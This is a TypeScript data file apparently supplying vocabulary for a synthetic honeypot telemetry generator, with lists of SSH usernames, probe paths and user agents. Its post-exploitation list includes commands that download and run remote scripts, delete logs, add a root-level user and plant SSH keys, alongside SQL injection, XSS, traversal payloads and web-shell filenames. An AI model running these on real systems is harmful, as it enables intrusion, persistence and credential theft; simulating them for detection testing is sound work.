/** Vocabulary used by the synthetic telemetry generator. All values are inert. */

// Weighted helper lists (weight baked into tuple form for compactness)
export const sshUsers: [string, number][] = [
  ['root', 30], ['admin', 14], ['ubuntu', 6], ['pi', 5], ['oracle', 4], ['postgres', 4],
  ['test', 4], ['user', 4], ['git', 3], ['deploy', 3], ['centos', 2], ['ubnt', 2],
  ['backup', 2], ['ftpuser', 2], ['adm', 1], ['serviced', 1], ['minecraft', 1], ['csgoserver', 1],
];

export const decoyAcceptUsers: [string, number][] = [
  ['admin', 5], ['deploy', 3], ['ubuntu', 2],
];

export const sshCommandsBenign: string[] = [
  'uname -a', 'id', 'whoami', 'uptime', 'echo test', 'ls', 'ls -la', 'pwd',
  'cat /proc/cpuinfo', 'free -m', 'ps aux', 'netstat -antp', 'history',
];

export const sshCommandsRecon: string[] = [
  'cat /etc/passwd', 'cat /etc/shadow', 'ls -la /root', 'ip a', 'crontab -l',
  'cat ~/.ssh/authorized_keys', 'w', 'find / -name "*.pem" 2>/dev/null',
  'cat /etc/ssh/sshd_config', 'last -20', 'ls -la /home',
];

export const sshCommandsPostExploit: string[] = [
  'wget http://{host}/s.sh -O /tmp/s.sh',
  'curl -fsSL http://{host}/bin/x86_64 -o /tmp/systemd-private',
  'chmod +x /tmp/s.sh && /tmp/s.sh',
  'nohup /tmp/kdevtmpfsi &',
  'python3 -c "import pty; pty.spawn(\'/bin/sh\')"',
  'rm -rf /var/log/secure /var/log/wtmp',
  'useradd -o -u 0 -g 0 svc-backup',
  'echo "ssh-rsa AAAAB3NzaC1yc2E[audit-fingerprint]" >> ~/.ssh/authorized_keys',
  'history -c && unset HISTFILE',
  'tar -czf /tmp/archive.tgz /etc --exclude=/etc/mtab',
];

export const externalHosts: [string, number][] = [
  ['cdn-update-check.com', 4], ['metrics-collector.net', 3],
  ['wp-plugins-cache.net', 2], ['ntp-sync-services.com', 2],
];

export const httpPathsBenign: string[] = [
  '/', '/index.html', '/favicon.ico', '/robots.txt', '/static/app.js',
  '/assets/logo.svg', '/api/v1/health', '/about', '/css/main.css',
];

export const httpPathsProbe: string[] = [
  '/wp-login.php', '/wp-admin/setup-config.php', '/administrator/index.php', '/admin/login',
  '/phpmyadmin/', '/pma/', '/.env', '/.git/config', '/.git/HEAD', '/.svn/entries',
  '/backup.zip', '/backup.sql', '/db.sql', '/dump.sql', '/composer.json', '/package.json',
  '/server-info', '/actuator/env', '/actuator/heapdump', '/console/', '/manager/html',
  '/cgi-bin/luci', '/HNAP1', '/GponForm/diag_Form', '/solr/admin/', '/jenkins/login',
  '/api/v1/pods', '/_search?pretty', '/owa/auth/logon.aspx', '/autodiscover/autodiscover.json',
  '/_profiler/phpinfo', '/phpinfo.php', '/info.php', '/telescope/requests', '/config.json',
  '/debug/vars', '/metrics', '/xmlrpc.php', '/shell?cat+/etc/shadow', '/download/file.ext',
];

export const httpAuthPaths: string[] = [
  '/login', '/api/login', '/wp-login.php', '/auth/sign-in', '/user/login', '/signin',
];

export const sqliPatterns: string[] = [
  "' OR '1'='1' --", "' OR 1=1--", "admin'--", "' UNION SELECT NULL,version()--",
  "1' AND SLEEP(5)--", "1 UNION ALL SELECT NULL,NULL,table_name FROM information_schema.tables--",
  "'; DROP TABLE users;--", "1 AND (SELECT * FROM users)='x'",
];

export const xssPatterns: string[] = [
  '<script>alert(1)</script>', '<img src=x onerror=alert(1)>',
  '" onmouseover="alert(1)" "', '<svg/onload=alert(1)>',
];

export const traversalPaths: string[] = [
  '/etc/passwd', '/etc/shadow', '/windows/win.ini', '/boot.ini',
  '../../etc/passwd', '....//....//etc/passwd', '/proc/self/environ',
];

export const userAgentStrings: [string, number][] = [
  ['Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36', 22],
  ['Mozilla/5.0 (X11; Linux x86_64) Firefox/121.0', 10],
  ['Mozilla/5.0 (Linux; Android 13; SM-G991B) Chrome/119.0 Mobile Safari/537.36', 8],
  ['python-requests/2.31.0', 12], ['python-urllib3/2.1.0', 5],
  ['Go-http-client/1.1', 6], ['curl/8.4.0', 7], ['Wget/1.21.4', 5],
  ['Masscan/1.3.2', 3], ['ZGrab/0.1.0', 4], ['Nmap Scripting Engine', 3],
  ['WordPress/6.4; https://wp-scanner.net', 2], ['libwww-perl/6.67', 2],
];

export const ftpCommands: string[] = [
  'LIST', 'LIST -la', 'CWD /pub', 'CWD /upload', 'PWD', 'TYPE I', 'PASV',
  'RETR backup.zip', 'RETR db-export.tar.gz', 'RETR invoices_2026.pdf',
  'SIZE /pub/keys.txt', 'MKD .hidden', 'DELE readme.txt', 'SITE EXEC /bin/id',
];

export const ftpUploadFiles: string[] = [
  'bot.php', 'shell.jpg.php', 'upd.php', 'index2.php', 'ws0.php',
];

export const mysqlUsers: [string, number][] = [
  ['root', 30], ['mysql', 6], ['admin', 8], ['test', 6], ['dbadmin', 5],
  ['backup', 4], ['wordpress', 4], ['remote', 3], ['sa', 2],
];

export const mysqlQueriesSuspicious: string[] = [
  'SELECT User,Host,authentication_string FROM mysql.user',
  'SELECT table_name FROM information_schema.tables',
  'SHOW DATABASES', 'SELECT version()',
  'SELECT load_file("/etc/passwd")',
  'GRANT ALL ON *.* TO "dba"@"%"',
  'CREATE USER "sysadm"@"%" IDENTIFIED BY [REDACTED]',
  'SELECT host,user FROM mysql.user WHERE Create_user_priv="Y"',
];

export const analystNames: string[] = [
  'A. Reyes', 'M. Okafor', 'J. Lindqvist', 'S. Tanaka', 'D. Petrov',
];

export const blacklistNames: string[] = [
  'ABUSEIPDB', 'SPAMHAUS_DROP', 'FIREHOL_L1', 'BLOCKLIST_DE', 'DATAPLANE_SSH', 'CINS_ARMY',
];

export const indicatorTagByClassification: Record<string, string[]> = {
  'Credential brute force': ['bruteforce', 'ssh'],
  'Post-auth shell activity': ['malware', 'post-exploitation'],
  'Network service scanning': ['scanner', 'reconnaissance'],
  'Web application probing': ['scanner', 'web'],
  'SQL injection attempts': ['sqli', 'web'],
  'Credential stuffing': ['stuffing', 'web'],
  'Anonymous FTP access': ['ftp', 'default-accounts'],
  'FTP credential brute force': ['bruteforce', 'ftp'],
  'Database credential attacks': ['bruteforce', 'database'],
  'Known research scanner': ['research', 'benign'],
};
